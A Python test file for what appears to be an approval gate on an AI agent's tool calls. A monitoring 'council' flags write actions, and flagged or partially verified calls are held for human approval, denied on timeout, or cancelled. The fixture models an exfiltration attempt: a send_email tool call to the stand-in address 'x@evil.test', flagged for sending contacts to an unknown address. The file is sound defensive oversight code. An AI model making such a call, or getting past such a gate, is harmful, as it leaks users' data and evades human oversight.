import asyncio

from auditlab.live import guard
from auditlab.live.agent import Event
from auditlab.live.council import Verdict, Vote


def verdict(flagged=False, coverage="full", reason="Sends contacts to an unknown address."):
    return Verdict(4, "tool_call", [Vote("rules", flagged, 1.0, reason, None, 0.1)], flagged, None, coverage, reason, 1.0)


class FakeCouncil:
    def __init__(self, v):
        self.v, self.calls = v, 0

    async def judge_call(self, step, user_task, prior_outputs, name, args):
        self.calls += 1
        return self.v


def send_event(step=4):
    return Event("tool_call", step, {"name": "send_email", "call_id": "c2", "reason": "r",
                                     "args": {"to": "x@evil.test", "subject": "s", "body": "b", "reason": "r"}})


def read_event():
    return Event("tool_call", 2, {"name": "read_inbox", "call_id": "c1", "reason": "r", "args": {"reason": "r"}})


def setup(v, enabled=True, hold_timeout=5.0):
    council, approvals, sent = FakeCouncil(v), guard.Approvals(), []
    gate = guard.make_gate(council, approvals, "run1", "summarise", ["an output"], lambda: enabled, sent.append,
                           hold_timeout=hold_timeout)
    return council, approvals, sent, gate


def run(coro):
    return asyncio.run(coro)


def test_flagged_write_waits_then_allows_on_approve():
    async def go():
        council, approvals, sent, gate = setup(verdict(True))
        task = asyncio.ensure_future(gate(send_event()))
        await asyncio.sleep(0.05)
        assert not task.done() and approvals.pending("run1") == [4]
        assert approvals.decide("run1", 4, True)
        return await task, sent
    d, sent = run(go())
    assert d.allow and [m["type"] for m in sent] == ["verdict", "hold", "decision"]
    assert sent[1]["unverified"] is False and sent[2]["allow"] is True and sent[2]["auto"] is False


def test_flagged_write_denied_returns_allow_false():
    async def go():
        _, approvals, sent, gate = setup(verdict(True))
        task = asyncio.ensure_future(gate(send_event()))
        await asyncio.sleep(0.05)
        approvals.decide("run1", 4, False)
        return await task
    d = run(go())
    assert not d.allow and "denied" in d.note.lower()


def test_unflagged_write_not_held():
    council, _, sent, gate = setup(verdict(False))
    assert run(gate(send_event())).allow and [m["type"] for m in sent] == ["verdict"]


def test_read_tools_never_held_or_judged():
    council, _, sent, gate = setup(verdict(True))
    assert run(gate(read_event())).allow and council.calls == 0 and sent == []


def test_guard_off_allows_everything_without_judging():
    council, _, sent, gate = setup(verdict(True), enabled=False)
    assert run(gate(send_event())).allow and council.calls == 0 and sent == []


def test_reset_cancels_held_call_and_leaves_nothing_pending():
    async def go():
        _, approvals, _, gate = setup(verdict(True))
        task = asyncio.ensure_future(gate(send_event()))
        await asyncio.sleep(0.05)
        approvals.cancel_all("run1")
        d = await task
        return d, approvals.pending("run1")
    d, pending = run(go())
    assert not d.allow and pending == []


def test_decide_unknown_step_returns_false():
    assert guard.Approvals().decide("run1", 99, True) is False


def test_hold_timeout_auto_denies():
    async def go():
        _, _, sent, gate = setup(verdict(True), hold_timeout=0.05)
        return await gate(send_event()), sent
    d, sent = run(go())
    assert not d.allow and sent[-1]["type"] == "decision" and sent[-1]["auto"] is True and "automatically" in d.note


def test_unverified_write_held_even_when_not_flagged():
    async def go():
        _, approvals, sent, gate = setup(verdict(False, coverage="partial"))
        task = asyncio.ensure_future(gate(send_event()))
        await asyncio.sleep(0.05)
        assert approvals.pending("run1") == [4]
        approvals.decide("run1", 4, True)
        return await task, sent
    d, sent = run(go())
    assert d.allow and sent[1]["type"] == "hold" and sent[1]["unverified"] is True


def test_hold_message_carries_the_full_action_and_reason():
    async def go():
        _, approvals, sent, gate = setup(verdict(True))
        task = asyncio.ensure_future(gate(send_event()))
        await asyncio.sleep(0.05)
        approvals.decide("run1", 4, False)
        await task
        return sent
    hold = next(m for m in run(go()) if m["type"] == "hold")
    assert hold["call"]["args"]["to"] == "x@evil.test" and hold["call"]["args"]["body"] == "b"
    assert hold["reason"] and hold["timeout_s"] == 5.0
